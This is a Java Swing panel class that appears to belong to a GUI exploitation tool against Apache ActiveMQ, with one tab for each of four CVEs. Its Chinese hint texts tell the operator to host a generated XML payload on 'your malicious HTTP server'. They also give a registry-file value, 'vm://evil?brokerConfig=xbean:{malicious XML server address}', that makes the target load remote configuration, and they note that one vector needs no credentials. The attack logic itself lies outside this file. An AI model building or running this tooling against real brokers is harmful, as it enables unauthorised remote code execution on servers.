package cc.kiiy.ui;

import javax.swing.*;
import javax.swing.border.EmptyBorder;
import javax.swing.border.TitledBorder;
import java.awt.*;
import java.awt.event.ActionListener;

public class JolokiaLoadXmlPanel extends JPanel {

    private JTabbedPane tabbedPane;

    // CVE-2026-34197 Components
    private JButton injectCVE202634197Button;
    private JButton clearNCCVE202634197Button;
    private JTextArea cve202634197ResultArea;

    // CVE-2026-40466 Components
    private JButton injectCVE202640466Button;
    private JButton clearNCCVE202640466Button;
    private JTextArea cve202640466ResultArea;

    // CVE-2026-42588 Components
    private JButton injectCVE202642588Button;
    private JButton clearNCCVE202642588Button;
    private JTextArea cve202642588ResultArea;

    // CVE-2026-149118 Components (WebSocket 子协议注入)
    private JTextField cve2026149118WsPortField;
    private JButton injectCVE2026149118Button;
    private JTextArea cve2026149118ResultArea;

    public JolokiaLoadXmlPanel() {
        setLayout(new BorderLayout(10, 10));
        setBorder(new EmptyBorder(10, 10, 10, 10));

        tabbedPane = new JTabbedPane();
        tabbedPane.addTab("CVE-2026-34197", createCVE202634197Panel());
        tabbedPane.addTab("CVE-2026-40466", createCVE202640466Panel());
        tabbedPane.addTab("CVE-2026-42588", createCVE202642588Panel());
        tabbedPane.addTab("CVE-2026-149118", createCVE2026149118Panel());

        add(tabbedPane, BorderLayout.CENTER);
    }

    private JPanel createCVE202634197Panel() {
        JPanel panel = new JPanel(new BorderLayout(10, 10));
        Font font = new Font("Microsoft YaHei UI", Font.PLAIN, 14);

        clearNCCVE202634197Button = new JButton("清除NC连接");
        clearNCCVE202634197Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));
        
        injectCVE202634197Button = new JButton("远程加载xml");
        injectCVE202634197Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));

        JPanel buttonPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 10, 5));
        buttonPanel.add(clearNCCVE202634197Button);
        buttonPanel.add(injectCVE202634197Button);

        cve202634197ResultArea = new JTextArea(10, 50);
        cve202634197ResultArea.setFont(font);
        cve202634197ResultArea.setEditable(false);
        cve202634197ResultArea.setLineWrap(true);
        cve202634197ResultArea.setWrapStyleWord(true);
        cve202634197ResultArea.setText("提示：请先在“BeanXML生成”面板中生成 XML 载荷，\n并将其部署到你的恶意 HTTP 服务器的根路径下。");

        JPanel resultPanel = new JPanel(new BorderLayout(5, 5));
        resultPanel.setBorder(new TitledBorder("执行输出"));
        resultPanel.add(new JScrollPane(cve202634197ResultArea), BorderLayout.CENTER);

        panel.add(buttonPanel, BorderLayout.NORTH);
        panel.add(resultPanel, BorderLayout.CENTER);

        return panel;
    }

    private JPanel createCVE202640466Panel() {
        JPanel panel = new JPanel(new BorderLayout(10, 10));
        Font font = new Font("Microsoft YaHei UI", Font.PLAIN, 14);

        clearNCCVE202640466Button = new JButton("清除NC连接");
        clearNCCVE202640466Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));
        
        injectCVE202640466Button = new JButton("远程加载xml");
        injectCVE202640466Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));

        JPanel buttonPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 10, 5));
        buttonPanel.add(clearNCCVE202640466Button);
        buttonPanel.add(injectCVE202640466Button);
        
        cve202640466ResultArea = new JTextArea(10, 50);
        cve202640466ResultArea.setFont(font);
        cve202640466ResultArea.setEditable(false);
        cve202640466ResultArea.setLineWrap(true);
        cve202640466ResultArea.setWrapStyleWord(true);
        cve202640466ResultArea.setText("提示：请先在“BeanXML生成”面板中生成 XML 载荷，\n并将其部署到你的恶意 HTTP 服务器的根路径下。\n还需要在恶意 HTTP 服务器下创建一个 /discovery-registry/default 文件，内容为：\nvm://evil?brokerConfig=xbean:{恶意XML服务器地址}");

        JPanel resultPanel = new JPanel(new BorderLayout(5, 5));
        resultPanel.setBorder(new TitledBorder("执行输出"));
        resultPanel.add(new JScrollPane(cve202640466ResultArea), BorderLayout.CENTER);

        panel.add(buttonPanel, BorderLayout.NORTH);
        panel.add(resultPanel, BorderLayout.CENTER);

        return panel;
    }

    private JPanel createCVE202642588Panel() {
        JPanel panel = new JPanel(new BorderLayout(10, 10));
        Font font = new Font("Microsoft YaHei UI", Font.PLAIN, 14);

        clearNCCVE202642588Button = new JButton("清除NC连接");
        clearNCCVE202642588Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));
        
        injectCVE202642588Button = new JButton("远程加载xml");
        injectCVE202642588Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));

        JPanel buttonPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 10, 5));
        buttonPanel.add(clearNCCVE202642588Button);
        buttonPanel.add(injectCVE202642588Button);

        cve202642588ResultArea = new JTextArea(10, 50);
        cve202642588ResultArea.setFont(font);
        cve202642588ResultArea.setEditable(false);
        cve202642588ResultArea.setLineWrap(true);
        cve202642588ResultArea.setWrapStyleWord(true);
        cve202642588ResultArea.setText("提示：请先在“BeanXML生成”面板中生成 XML 载荷，\n并将其部署到你的恶意 HTTP 服务器的根路径下。");

        JPanel resultPanel = new JPanel(new BorderLayout(5, 5));
        resultPanel.setBorder(new TitledBorder("执行输出"));
        resultPanel.add(new JScrollPane(cve202642588ResultArea), BorderLayout.CENTER);

        panel.add(buttonPanel, BorderLayout.NORTH);
        panel.add(resultPanel, BorderLayout.CENTER);

        return panel;
    }

    private JPanel createCVE2026149118Panel() {
        JPanel panel = new JPanel(new BorderLayout(10, 10));
        Font font = new Font("Microsoft YaHei UI", Font.PLAIN, 14);

        JLabel wsPortLabel = new JLabel("WebSocket端口:");
        wsPortLabel.setFont(font);

        cve2026149118WsPortField = new JTextField("61614", 6);
        cve2026149118WsPortField.setFont(font);
        cve2026149118WsPortField.setToolTipText("ActiveMQ WebSocket 传输端口，默认 61614");

        injectCVE2026149118Button = new JButton("远程加载xml");
        injectCVE2026149118Button.setFont(new Font("Microsoft YaHei UI", Font.BOLD, 14));

        JPanel buttonPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 10, 5));
        buttonPanel.add(wsPortLabel);
        buttonPanel.add(cve2026149118WsPortField);
        buttonPanel.add(injectCVE2026149118Button);

        cve2026149118ResultArea = new JTextArea(10, 50);
        cve2026149118ResultArea.setFont(font);
        cve2026149118ResultArea.setEditable(false);
        cve2026149118ResultArea.setLineWrap(true);
        cve2026149118ResultArea.setWrapStyleWord(true);
        cve2026149118ResultArea.setText("提示：请先在“BeanXML生成”面板中生成 XML 载荷，\n"
                + "并将其部署到你的恶意 HTTP 服务器（即上方“恶意XML服务器地址”指向的文件）。\n"
                + "该向量走 ActiveMQ 的 WebSocket 传输端口（默认 61614），走原始 HTTP Upgrade 请求，\n"
                + "不经过 Jolokia、也不需要用户名密码");

        JPanel resultPanel = new JPanel(new BorderLayout(5, 5));
        resultPanel.setBorder(new TitledBorder("执行输出"));
        resultPanel.add(new JScrollPane(cve2026149118ResultArea), BorderLayout.CENTER);

        panel.add(buttonPanel, BorderLayout.NORTH);
        panel.add(resultPanel, BorderLayout.CENTER);

        return panel;
    }

    public void addInjectCVE202634197Listener(ActionListener listener) {
        injectCVE202634197Button.addActionListener(listener);
    }
    
    public void addClearNCCVE202634197Listener(ActionListener listener) {
        clearNCCVE202634197Button.addActionListener(listener);
    }

    public void addInjectCVE202640466Listener(ActionListener listener) {
        injectCVE202640466Button.addActionListener(listener);
    }
    
    public void addClearNCCVE202640466Listener(ActionListener listener) {
        clearNCCVE202640466Button.addActionListener(listener);
    }

    public void addInjectCVE202642588Listener(ActionListener listener) {
        injectCVE202642588Button.addActionListener(listener);
    }
    
    public void addClearNCCVE202642588Listener(ActionListener listener) {
        clearNCCVE202642588Button.addActionListener(listener);
    }

    public void setCVE202634197ResultText(String text) {
        cve202634197ResultArea.setText(text);
    }
    
    public void setCVE202640466ResultText(String text) {
        cve202640466ResultArea.setText(text);
    }

    public void setCVE202642588ResultText(String text) {
        cve202642588ResultArea.setText(text);
    }

    public void addInjectCVE2026149118Listener(ActionListener listener) {
        injectCVE2026149118Button.addActionListener(listener);
    }

    public void setCVE2026149118ResultText(String text) {
        cve2026149118ResultArea.setText(text);
    }

    public int getCVE2026149118WsPort() {
        try {
            return Integer.parseInt(cve2026149118WsPortField.getText().trim());
        } catch (Exception e) {
            return 61614;
        }
    }

}
